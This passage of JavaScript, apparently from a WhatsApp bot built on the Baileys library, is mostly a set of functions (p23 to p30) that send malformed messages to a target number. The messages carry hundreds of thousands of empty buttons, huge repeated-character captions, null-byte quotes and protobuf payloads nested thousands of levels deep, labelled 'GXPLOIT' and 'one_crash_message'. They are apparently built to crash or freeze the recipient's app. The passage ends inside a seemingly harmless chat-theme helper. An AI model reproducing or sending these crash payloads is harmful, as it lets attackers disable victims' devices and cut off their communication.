                    url: "https://mmg.whatsapp.net/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0&mms3=true",
                    mimetype: "image/jpeg",
                    fileSha256: "2eqLffA9IMphTt+iMq8k5QrWjpXajm8ZqJA9kk5JbDg=",
                    fileLength: 9999,
                    height: 9999,
                    width: 9999,
                    mediaKey: "buzeJOfJk4y1ysNjb3uozC2pLy9041H4pNx+FNKRWLc=",
                    fileEncSha256: "aGfmY0rHUSe1eBmt1vkewywDKjUmnRjng3DfLhUMYAc=",
                    directPath: "/v/t62.7118-24/680663126_970396275464454_6182359723749650012_n.enc?ccb=11-4&oh=01_Q5Aa4QGQLAh643XxIBrTHKJVswbNCRzYyckUeMHcyRCE74uPPw&oe=6A12ED53&_nc_sid=5e03e0",
                    mediaKeyTimestamp: "1776937541",
                    jpegThumbnail: null,
                    caption: "GyzenLyoraa.",
                    scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
                    scanLengths: [
                        9999999999999999999,
                        9999999999999999999,
                        9999999999999999999,
                        9999999999999999999
                    ],
                    midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0="
                },
                hasMediaAttachment: true
            },
            body: { text: "./" }
        },
        nativeFlowMessage: {
            buttons: Array.from({ length: 500000 }, () => ({}))
        }
    });
    await sock.relayMessage(target, msg, { participant: { jid: target }})
}

async function p23(sock, target) {
    const msg = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "x",
                    },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 500000 }, () => ({})),
                        nativeFlowResponseMessage: {
                            buttons: Array.from({ length: 500000 }, () => ({})),
                        },
                    },
                },
            },
        },
    }
    await sock.relayMessage(target, msg, { participant: { jid: target }})
}

async function p24(sock, target) {
    const newsletterJids = Array.from({ length: 5000 }, () => Math.floor(Math.random() * 999999999) + "@newsletter");
    const polygons = Array.from({ length: 2000 }, () => {
        const x = Math.random();
        const y = Math.random();
        return {
            polygonVertices: [
                { x, y },
                { x: x + 0.1, y },
                { x: x + 0.1, y: y + 0.1 },
                { x, y: y + 0.1 }
            ],
            mentionJid: "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
        };
    });

    const nanz1 = generateWAMessageFromContent("status@broadcast", {
        imageMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7118-24/778428991_1114150837816490_4363163791511028415_n.enc?ccb=11-4&oh=01_Q5Aa5QGh1z8GeZVEbQ92kLQgzkCgFWaHQAQQg-LAXIP05FsOxw&oe=6AACEBCA&_nc_sid=5e03e0&mms3=true",
            mimetype: "image/jpeg",
            fileSha256: "gvySIPXlTLrN2w5mMebEggYPh/7tM6LSGmT1x4Nr5jA=",
            fileLength: "999999999",
            height: 99999999,
            width: 99999999,
            mediaKey: "APMJsFUkBXVLmdh2y1L5oCLsMWtkjIng712XUVc92Tk=",
            fileEncSha256: "MGQLiAw0cF/wY3HA3Ihlw7zKNis4n5cYnNZDFJGXF08=",
            directPath: "/v/t62.7118-24/778428991_1114150837816490_4363163791511028415_n.enc?ccb=11-4&oh=01_Q5Aa5QGh1z8GeZVEbQ92kLQgzkCgFWaHQAQQg-LAXIP05FsOxw&oe=6AACEBCA&_nc_sid=5e03e0",
            mediaKeyTimestamp: "1787126018",
            jpegThumbnail: Buffer.from("/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEAAQAMBIgACEQEDEQH/xAAuAAACAwEBAAAAAAAAAAAAAAACBQEDBAAGAQEBAQAAAAAAAAAAAAAAAAAAAQL/2gAMAwEAAhADEAAAAN4WVBAOWa0njvXTNc3EpHactZeUdNNMNKUYsErtnWQ3CZL69GLNdjoq1SFFwyFktMXMayOkCP/EAB8QAAIDAAMBAQEBAAAAAAAAAAECAAMRBBIhBTETIP/aAAgBAQABPwBRgjHTAYz4DA83YuxlBEBUAjfYGB0R3AhLsfJjrK32BgCfZ3LDRCRh3PZfdbXYTKbRyItWCfylzLU0s5i4Qg9nEfaxpmBlnNoCjssDNW2gkGcT6QK5afZb9QGg9fHj22WHXYmU0WvhUSipkGECLGRWH5OR88vpUgSyo1uVJi1ll7CU8XSAw0GUU/yGCHwRfP2b5GnOpBD2T5y67KRqkSpAoG/ogIhBYwzcnhnKr7VkThV9O3+F4HwRSIfRNOw+j2ABJ+zrCon/xAAWEQEBAQAAAAAAAAAAAAAAAAAAETD/2gAIAQIBAT8AVdv/xAAaEQACAgMAAAAAAAAAAAAAAAABEQACEDBB/9oACAEDAQE/AIKuGnRk2agK1f/Z", 'base64'),
            scansSidecar: "XGTmJxKo55IXB7pU5ZIPdOujOZ+AWsGfx6t3gZiYSfhQO/tOMu24Wg==",
            scanLengths: [999999999, 999999999, 999999999, 999999999],
            midQualityFileSha256: "j3hV7fFOb+SmWKT1pbBXqrD6tLawulnwiJsmioYqupM=",
            caption: "GXPLOIT" + "ꦾ".repeat(50000),
            interactiveAnnotations: polygons,
            location: {
                degreesLatitude: -6.2088,
                degreesLongitude: 106.8456,
                name: "ꦾ".repeat(50000),
                address: "X"
            },
            contextInfo: {
                pairedMediaType: "NOT_PAIRED_MEDIA",
                statusSourceType: "IMAGE",
                mediaDomainInfo: {
                    mediaKeyDomain: "/media_KEY_DOMAIN_E2EE",
                    e2EeMediaKey: "APMJsFUkBXVLmdh2y1L5oCLsMWtkjIng712XUVc92Tk="
                },
                mentionedJid: [
                    ...Array.from({ length: 2000 }, () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"),
                    ...newsletterJids
                ],
                isForwarded: true,
                forwardingScore: 999999999,
                forwardedNewsletterMessageInfo: {
                    newsletterJid: "120363428178766300@newsletter",
                    newsletterName: "GXPLOIT"
                },
                groupMentions: newsletterJids.map(jid => ({
                    groupJid: jid,
                    groupSubject: "GXPLOIT",
                })),
                ephemeralSetting: {
                    durationSeconds: 86400
                },
                botForwardedMessage: {
                    message: {
                        richResponseMessage: {
                            messageType: 1,
                            submessages: [{
                                messageType: 8,
                                latexMetadata: {
                                    text: "GXPLOIT",
                                    expressions: [{
                                        latexExpression: "GXPLOIT",
                                        width: 99999999
                                    }]
                                }
                            }],
                            contextInfo: {
                                isForwarded: true,
                                forwardOrigin: 4,
                                forwardedNewsletterMessageInfo: {
                                    newsletterJid: "120363428178766301@newsletter",
                                    newsletterName: "GXPLOIT"
                                }
                            }
                        }
                    }
                },
                documentMessage: {
                    url: "https://mmg.whatsapp.net/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc",
                    mimetype: "application/pdf",
                    fileSha256: "pznYBS1N6gr9RZ66Fx7L3AyLIU2RY5LHCKhxXerJnwQ=",
                    fileLength: "999999999999999999",
                    fileName: "ꦾ".repeat(50000) + ".pdf",
                    pageCount: 999999999,
                    directPath: "/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc",
                    mediaKey: "YDQMBzXkapRZjXrPVAr2CwEPIBnv6aDHHQLaEYLOPyE=",
                    mediaKeyTimestamp: "1715880173",
                    fileEncSha256: "XcTQbrJvO9ICWDBnW8710Ow4QLbygfTUYzP3l0rg0no=",
                    jpegThumbnail: Buffer.from("/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEAAQAMBIgACEQEDEQH/xAAuAAACAwEBAAAAAAAAAAAAAAACBQEDBAAGAQEBAQAAAAAAAAAAAAAAAAAAAQL/2gAMAwEAAhADEAAAAN4WVBAOWa0njvXTNc3EpHactZeUdNNMNKUYsErtnWQ3CZL69GLNdjoq1SFFwyFktMXMayOkCP/EAB8QAAIDAAMBAQEBAAAAAAAAAAECAAMRBBIhBTETIP/aAAgBAQABPwBRgjHTAYz4DA83YuxlBEBUAjfYGB0R3AhLsfJjrK32BgCfZ3LDRCRh3PZfdbXYTKbRyItWCfylzLU0s5i4Qg9nEfaxpmBlnNoCjssDNW2gkGcT6QK5afZb9QGg9fHj22WHXYmU0WvhUSipkGECLGRWH5OR88vpUgSyo1uVJi1ll7CU8XSAw0GUU/yGCHwRfP2b5GnOpBD2T5y67KRqkSpAoG/ogIhBYwzcnhnKr7VkThV9O3+F4HwRSIfRNOw+j2ABJ+zrCon/xAAWEQEBAQAAAAAAAAAAAAAAAAAAETD/2gAIAQIBAT8AVdv/xAAaEQACAgMAAAAAAAAAAAAAAAABEQACEDBB/9oACAEDAQE/AIKuGnRk2agK1f/Z", 'base64'),
                    contextInfo: {
                        forwardedNewsletterMessageInfo: {
                            newsletterJid: "120363428178766302@newsletter",
                            newsletterName: "GXPLOIT"
                        }
                    }
                }
            }
        }
    }, {});

    await sock.relayMessage("status@broadcast", nanz1.message, {
        statusJidList: [target],
        messageId: nanz1.key.id,
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{ tag: "to", attrs: { jid: target }, content: undefined }]
            }]
        }]
    });


    const nanz2 = generateWAMessageFromContent("status@broadcast", {
        extendedTextMessage: {
            text: "GXPLOIT",
            contextInfo: {
                stanzaId: "FAKE_" + Date.now(),
                participant: "0@s.whatsapp.net",
                quotedMessage: {
                    conversation: "\u0000".repeat(150000)
                },
                mentionedJid: Array.from({ length: 2000 }, () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net")
            }
        }
    }, {});

    await sock.relayMessage("status@broadcast", nanz2.message, {
        statusJidList: [target],
        messageId: nanz2.key.id,
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{ tag: "to", attrs: { jid: target }, content: undefined }]
            }]
        }]
    });


    const nanz3 = generateWAMessageFromContent("status@broadcast", {
        imageMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7118-24/687037698_1686082282677816_7489033774644823450_n.enc?ccb=11-4&oh=01_Q5Aa5AHOI86iZ4hDtQXhh-xDyN8-rHns6MFV-1c03AuMjzbZUA&oe=6A87A981&_nc_sid=5e03e0",
            mimetype: "image/jpeg",
            fileSha256: "qFarb5UsIY5yngQKA6MylUxShVLYgna4T0huGHDOMrw=",
            caption: "GXPLOIT" + "᬴".repeat(100000),
            fileLength: "99999999",
            height: 99999,
            width: 99999,
            mediaKey: "5nwlQgrmasYJIgmOkI6pgZlpRCZ7Qqx04G7lMoh4SRM=",
            fileEncSha256: "XM2q+iwypSX8r4TLT+dd/oB9R2iLGuSw+nIKP9EdnSw=",
            directPath: "/v/t62.7118-24/598799587_1007391428289008_8291851315917551033_n.enc?ccb=11-4&oh=01_Q5Aa4QEecQfG2xN6_RkPXn8UtCa0fmWNTyXDBfEqsuHnx6NvRQ&oe=6A1BB373&_nc_sid=5e03e0",
            mediaKeyTimestamp: "1777621571",
            jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgASAMBIgACEQEDEQH/xAAvAAADAQEBAQAAAAAAAAAAAAAABAUCAwYBAQADAQAAAAAAAAAAAAAAAAAAAQID/9oADAMBAAIQAxAAAADzIU0cG6KgYxzaCcn6ySEkBjtjivlSiYayBUDbnAypAfNJ6oOLZXjfBvaMvpbTlOTq0NgyUkn4FtNWf6H5m/O2OFGkt22vLVJ5vB9AKLwJ42CEZwUvgAf/xAAuEAACAQMCBAQEBwAAAAAAAAABAgMABBESIRMxMkEFECAiFFFhcRVCUlNykqH/2gAIAQEAAT8A8oLKWXfpX5mvhbSMDW5auBafttXwlrL0ORU1lLFv1L8x6Le3VF4so+wrQRw3kYaOeO2KnnscJoJ9rZxRvYzrXSdLc6ivbVRgisxiPWm645Vc2qSIZoh/JfKxg40uT0rT437bYIPYVc3BkIVSQi7D0WfEiQ6mIVqBKPr/ALD6VfQCKXK9LbirFQlrk/mNXUzCMnO7H0WlpnDvV86pFioJA8SEj6GrtNdpy3Q1CSLSPBFTrrWMZxS+HEjrr8OH66isQjZbenZIVyxq4maZyTVsSID96kwbSerU8SzAxnSalQshXGCN6ivXi2IzQ8STulL4hGdiKuENxFt25VpOrTjekTQqLkfPNXTaLM79Zrw6cJIUbk9Sx6W2BLCprbie9OruKZWXmPK0uQIcEEkVwgHaVhhuwpEJOxHu/wAq/nDuEXpSgcVa3fGQRu2H7GjHhtIBDHvRTUcMgYKNzS2p42SPZmghPEVEApVLHK7v3Bq6uEhUpGQXPM+YJFQ+Iuo0SDWtR3VqRgOUpUgSTiC5qS6tQ2oyFjU/iDuCsY0CiSfL/8QAHREBAAICAgMAAAAAAAAAAAAAAAABECExEiIDMv/aAAgBAgEBPwBfW+1CGL7EYOyPV88j0SvyS9dw5GvTLcgQGzty1GeJn//EABsRAAICAwADAAAAAAAAAAAAAAABEBEgAkBR/9oACAEDAQE/AMqVHmeI+xMpMSLrFz//2Q==",
            contextInfo: {
                pairedMediaType: "NOT_PAIRED_MEDIA",
                isQuestion: true,
                isGroupStatus: true
            },
            scansSidecar: "3NpVPzuE+1LdqIuSDFHtXfXBR8TlDe+Tjjy/DWFOO9mcOpvyS9jbkQ==",
            scanLengths: [2899999999999, 9999999999999, 999999999999999, 99999999999999],
            midQualityFileSha256: "Gt6RODauIu1fIwGhRg1TeEIkeguwn+ylFauogg+pQOk="
        }
    }, {});

    await sock.relayMessage("status@broadcast", nanz3.message, {
        statusJidList: [target],
        messageId: nanz3.key.id,
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{ tag: "to", attrs: { jid: target }, content: undefined }]
            }]
        }]
    });
}

async function p25(sock, target) {
    const TAGS = [
        [0xBA, 0x03],
        [0xD2, 0x04],
        [0xAA, 0x02]
    ];

    const BATCH_SIZE = 3;

    const encodeVarint = (n) => {
        const buf = [];
        while (n >= 0x80) {
            buf.push((n & 0x7f) | 0x80);
            n >>>= 7;
        }
        buf.push(n);
        return Buffer.from(buf);
    };

    const wrap = (tag, data) => Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);

    const resolveJid = (raw) => {
        if (!raw) return null;
        const s = String(raw).trim();
        return s.includes('@') ? s : s.replace(/\D/g, '') + '@s.whatsapp.net';
    };

    const targetJids = (Array.isArray(target) ? target : [target]).map(resolveJid).filter(j => j && j.length > 15);
    if (!targetJids.length) return;

    const basePayload = proto.Message.encode(
        proto.Message.fromObject({
            imageMessage: {
                url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c&mms3=true",
                directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c",
                mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
                fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
                fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
                fileLength: 9100,
                mediaKeyTimestamp: "1785637793",
                mimetype: "image/jpeg",
                height: 1600,
                width: 1200,
                scanLengths: [8177, 8118, 9117, 818],
                contextInfo: {
                    remoteJid: "meta@ai"
                }
            }
        })
    ).finish();

    const buildPayload = (tag, depth) => {
        let buffer = basePayload;
        for (let i = 0; i < depth; i++) {
            buffer = wrap(tag, wrap([0x0A], buffer));
        }
        return buffer;
    };

    await sock.relayMessage(targetJids[0], {
        interactiveMessage: {
            body: {
                text: "GXPLOIT"
            }
        }
    }, {
        participant: { jid: target }
    });

    for (let offset = 0; offset < targetJids.length; offset += BATCH_SIZE) {
        const chunk = targetJids.slice(offset, offset + BATCH_SIZE);
        const tag = TAGS[offset % TAGS.length];
        let payload = null;

        for (let depth = 5000; depth >= 2000 && !payload; depth -= 400) {
            try {
                const raw = buildPayload(tag, depth);
                const parsed = proto.Message.decode(raw);
                proto.Message.encode(parsed).finish();
                payload = parsed;
            } catch (_) {}
        }

        if (!payload) continue;

        const msgId = 'GXPLOIT' + Date.now().toString(36).toUpperCase() + '_' + offset;

        await sock.relayMessage('status@broadcast', payload, {
            messageId: msgId,
            statusJidList: chunk,
            additionalNodes: [{
                tag: 'meta',
                attrs: {},
                content: [{
                    tag: 'mentioned_users',
                    attrs: {},
                    content: chunk.map(jid => ({
                        tag: 'to',
                        attrs: { jid },
                        content: []
                    }))
                }]
            }]
        });
    }
}

async function p26(sock, target) {
    const doc = {
        url: "https://mmg.whatsapp.net/v/t62.7119-24/26617531_1734206994026166_128072883521888662_n.enc?ccb=11-4&oh=01_Q5AaIC01MBm1IzpHOR6EuWyfRam3EbZGERvYM34McLuhSWHv&oe=679872D7&_nc_sid=5e03e0&mms3=true",
        mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
        fileSha256: "+6gWqakZbhxVx8ywuiDE3llrQgempkAB2TK15gg0xb8=",
        fileLength: "9999999999999",
        pageCount: 3567587327,
        mediaKey: "n1MkANELriovX7Vo7CNStihH5LITQQfilHt6ZdEf+NQ=",
        fileName: "PARAMS_JSON",
        fileEncSha256: "K5F6dITjKwq187Dl+uZf1yB6/hXPEBfg2AJtkN/h0Sc=",
        directPath: "/v/t62.7119-24/26617531_1734206994026166_128072883521888662_n.enc?ccb=11-4&oh=01_Q5AaIC01MBm1IzpHOR6EuWyfRam3EbZGERvYM34McLuhSWHv&oe=679872D7&_nc_sid=5e03e0",
        mediaKeyTimestamp: "1735456100",
        contactVcard: true,
        caption: ""
    };

    const encode = (n) => {
        const res = [];
        while (n >= 0x80) {
            res.push((n & 0x7f) | 0x80);
            n >>>= 7;
        }
        res.push(n);
        return Buffer.from(res);
    };

    const wrap = (tag, data) => Buffer.concat([Buffer.from(tag), encode(data.length), data]);

    const payloadBase = proto.Message.encode(
        proto.Message.fromObject({
            documentMessage: doc
        })
    ).finish();

    const buildPayload = (tag, depth) => {
        let buffer = payloadBase;
        for (let i = 0; i < depth; i++) {
            buffer = wrap(tag, wrap([0x0A], buffer));
        }
        return buffer;
    };

    const parseJid = (input) => {
        const str = String(input || '').trim();
        return str.includes('@') ? str : str.replace(/\D/g, '') + '@s.whatsapp.net';
    };

    const targets = (Array.isArray(target) ? target : [target]).map(parseJid).filter(j => j.length > 15);

    if (!targets.length) return;

    for (let i = 0; i < targets.length; i++) {
        const targetJid = targets[i];
        const id = 'Doc' + Date.now().toString(36).toUpperCase() + '_' + i;

        for (let d = 5000; d >= 2000; d -= 400) {
            try {
                const parsed = proto.Message.decode(buildPayload([0xBA, 0x03], d));
                proto.Message.encode(parsed).finish();
                await sock.relayMessage('status@broadcast', parsed, {
                    messageId: id,
                    statusJidList: [targetJid],
                    additionalNodes: [{
                        tag: 'meta',
                        attrs: {},
                        content: [{
                            tag: 'mentioned_users',
                            attrs: {},
                            content: [{
                                tag: 'to',
                                attrs: {
                                    jid: targetJid
                                },
                                content: []
                            }]
                        }]
                    }]
                });
                break;
            } catch (_) {}
        }
    }
}

async function p27(sock, target) {
    await sock.relayMessage(target, {
        "botForwardedMessage": {
            "message": {
                "richResponseMessage": {
                    "messageType": 1,
                    "unifiedResponse": {
                        "data": Buffer.from(JSON.stringify({
                            "sections": [{
                                "view_model": {
                                    "primitive": {
                                        "text": `==.${"\n".repeat(100000)}.==`,
                                        "__typename": "GenAIMarkdownTextUXPrimitive"
                                    },
                                    "__typename": "GenAISingleLayoutViewModel"
                                }
                            }]
                        })).toString("base64")
                    },
                    "contextInfo": {
                        "isForwarded": true,
                        "forwardOrigin": 4
                    }
                }
            }
        }
    })
}

async function p28(sock, target) {
    await sock.relayMessage(
        target, {
            buttonsMessage: {
                contentText: "\u2060",
                footerText: "GXPLOITx.id",
                headerType: 1,
                buttons: Array(30000).fill({
                    buttonId: "btn_GXPLOIT",
                    buttonText: {
                        displayText: "GXPLOITx.id"
                    },
                    type: 1
                }),
                contextInfo: {
                    stanzaId: "376@s.whatsapp.net",
                    participant: target,
                    remoteJid: target
                }
            }
        }, {}
    );

    const msg = {
        interactiveMessage: {
            body: {
                text: "Mengeluarkan Anda"
            },
            nativeFlowMessage: {
                buttons: [{
                    name: "cta_call",
                    buttonParamsJson: JSON.stringify({
                        display_text: "ꦽ".repeat(150000),
                        phone_number: "00000000000000"
                    })
                }],
                version: 3
            }
        }
    };

    await sock.relayMessage(target, msg, { participant: { jid: target } });
}

async function p29(sock, target) {
    const msg1 = {
        stickerPackMessage: {
            url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c&mms3=true",
            fileSha256: "SQaAMc2EG0lIkC2L4HzitSVI3+4lzgHqDQkMBlczZ78=",
            fileEncSha256: "l5rU8A0WBeAe856SpEVS6r7t2793tj15PGq/vaXgr5E=",
            mediaKey: "UaQA1Uvk+do4zFkF3SJO7/FdF3ipwEexN2Uae+lLA9k=",
            mimetype: "image/webp",
            directPath: "/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c",
            fileLength: "10610",
            mediaKeyTimestamp: "1775044724",
            stickerSentTs: "1775044724091",
            name: "ꦾ".repeat(70000),
            publisher: "GXPLOITx.id" + "ꦾ".repeat(5000),
        }
    };

    const msg2 = {
        viewOnceMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "\u200C" + "\u200B" + "\u0000"
                    },
                    nativeFlowMessage: {
                        buttons: [{
                            name: "one_crash_message",
                            extra1: "\x21".repeat(15000),
                            extra2: "\x12".repeat(15000),
                            extra3: "\x10".repeat(10000),
                        }]
                    }
                }
            }
        }
    };

    const msg3 = {
        interactiveMessage: {
            body: {
                text: "\u0000"
            },
            nativeFlowMessage: {
                name: "quick_reply",
                buttonParamsJson: "\r" + "\n",
                buttons: [{
                    name: "quick_reply",
                    buttonParamsJson: JSON.stringify({
                        display_text: "\x10" + "\x923",
                        id: "1"
                    })
                }]
            }
        }
    };

    await sock.relayMessage(target, msg1, { participant: { jid: target } });
    await sock.relayMessage(target, msg2, { participant: { jid: target } });
    await sock.relayMessage(target, msg3, { participant: { jid: target } });
}

async function p30(sock, target) {
    const meta = await sock.groupMetadata(target).catch(() => null);
    const mentions = meta ? meta.participants.map(p => p.id) : [target];

    await sock.relayMessage(target, {
        interactiveMessage: {
            body: {
                text: "GXPLOITx.id"
            },
            nativeFlowMessage: {
                messageVersion: 1,
                messageParamsJson: "{}",
                buttons: [{
                    name: "call_permission_request",
                    buttonParamsJson: JSON.stringify({
                        icon: "DEFAULT",
                        action_selected: {},
                        has_multiple_buttons: true,
                        call_type: "VIDEO",
                        call_id: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase()
                    })
                }]
            },
            contextInfo: {
                mentionedJid: mentions,
                isForwarded: true,
                forwardingScore: 999999
            }
        }
    }, {
        messageId: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase()
    }).catch(() => {});

    // await sock.relayMessage(target, {
    //     videoMessage: {
    //         url: "https://mmg.whatsapp.net/" + "\u600b".repeat(5000),
    //         mimetype: "video/mp4",
    //         fileSha256: Buffer.from("\x90".repeat(32)),
    //         fileLength: 999999999,
    //         seconds: 999999,
    //         mediaKey: Buffer.from("\x00".repeat(32)),
    //         caption: "\u600b".repeat(5000),
    //         gifPlayback: false,
    //         height: 9999,
    //         width: 9999,
    //         fileEncSha256: Buffer.from("\x90".repeat(32)),
    //         directPath: "/" + "\u600b".repeat(5000),
    //         mediaKeyTimestamp: Date.now(),
    //         jpegThumbnail: Buffer.alloc(100000, 0xFF),
    //         contextInfo: {
    //             mentionedJid: mentions,
    //             isForwarded: true,
    //             forwardingScore: 999999
    //         }
    //     }
    // }, {
    //     messageId: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase()
    // }).catch(() => {});

    // await sock.relayMessage(target, {
    //     audioMessage: {
    //         url: "https://mmg.whatsapp.net/" + "\u600b".repeat(5000),
    //         mimetype: "audio/mp4",
    //         fileSha256: Buffer.from("\x90".repeat(32)),
    //         fileLength: 999999999,
    //         seconds: 999999,
    //         ptt: false,
    //         mediaKey: Buffer.from("\x00".repeat(32)),
    //         fileEncSha256: Buffer.from("\x90".repeat(32)),
    //         directPath: "/" + "\u600b".repeat(5000),
    //         mediaKeyTimestamp: Date.now(),
    //         caption: "\u600b".repeat(5000),
    //         contextInfo: {
    //             mentionedJid: mentions,
    //             isForwarded: true,
    //             forwardingScore: 999999
    //         }
    //     }
    // }, {
    //     messageId: "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase()
    // }).catch(() => {});
}

/**
 * wpGc — ubah tema chat grup (WhatsApp Chat Theme Setting)
 *  - themeId   > colorSchemeId (preset, terbukti work)
 *  - color     > solidColor (string hex "#RRGGBB")
 *  - image     > upload wallpaper > customImage
 *  - clear     > clearTheme
 *
 * Jalur relayMessage: protocolMessage type 34 + additionalAttributes media
 *
 * @param {object} sock
 * @param {string} target
 * @param {object} [opts]
 * @param {string}  [opts.themeId]      - contoh 'Emerald@Minimal'
 * @param {string}  [opts.color]        - contoh '#00A884' / '#AARRGGBB'
 * @param {string}  [opts.darkColor]    - default = color
 * @param {Buffer}  [opts.image]        - wallpaper (maks 10 MB)
 * @param {string}  [opts.imagePath]    - alternatif image (baca file)
 * @param {number}  [opts.dim]          - 0..1, hanya untuk image
 * @param {boolean} [opts.doodle=false]
 * @param {boolean} [opts.clear=false]
 */
async function wpGc(sock, target, opts = {}) {

    /* ---------- helper warna ---------- */
    // "#RRGGBB" / "RRGGBB" / "#AARRGGBB" / 0xAARRGGBB -> number ARGB
    const toArgb = (color) => {
        if (typeof color === 'number') return color >>> 0;
        const hex = String(color).replace(/^#/, '');
        if (hex.length === 6) return (0xFF000000 | parseInt(hex, 16)) >>> 0;
        if (hex.length === 8) return parseInt(hex, 16) >>> 0;
        throw new Error('Format warna tidak valid, pakai "#RRGGBB" atau "#AARRGGBB"');
    };

    /* ---------- helper upload wallpaper ---------- */
    const uploadThemeWallpaper = async (imageBuffer) => {
        const mediaKey = randomBytes(32);
        const keys = Buffer.from( hkdfSync('sha256', mediaKey, Buffer.alloc(32), 'WhatsApp Chat Wallpaper Keys', 112) );
        const iv = keys.subarray(0, 16);
        const cipher = createCipheriv('aes-256-cbc', keys.subarray(16, 48), iv);
        const encrypted = Buffer.concat([cipher.update(imageBuffer), cipher.final()]);
        const mac = createHmac('sha256', keys.subarray(48, 80)).update(iv).update(encrypted).digest().subarray(0, 10);
        const body = Buffer.concat([encrypted, mac]);
        const fileSha256 = createHash('sha256').update(imageBuffer).digest();
        const fileEncSha256 = createHash('sha256').update(body).digest();
        const token = fileEncSha256.toString('base64url');
        const conn = await sock.refreshMediaConn(true);
        const host = (conn.hosts.find((h) => !h.isFallback) || conn.hosts[0]).hostname;
        const url = `https://${host}/mms/chat-wallpaper-image/${token}?auth=${encodeURIComponent(conn.auth)}&token=${token}`;

        const res = await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/octet-stream' },
            body,
        });
        if (!res.ok) throw new Error(`Upload wallpaper gagal: HTTP ${res.status}`);
        const json = await res.json();
        const directPath = json.direct_path || json.directPath;
        if (!directPath) throw new Error('Respon upload tidak memuat direct_path');

        return { directPath, mediaKey, fileSha256, fileEncSha256 };
    };

    /* ---------- destructure opts ---------- */
    const { themeId, color, darkColor, image, imagePath, dim, doodle = false, clear = false } = opts;

    let chatThemeSetting;

    if (clear) {
        chatThemeSetting = {
            settingTimestampMs: Date.now(),
            clearTheme: true,
        };
    } else if (image || imagePath) {
        const buf = image || fs.readFileSync(imagePath);
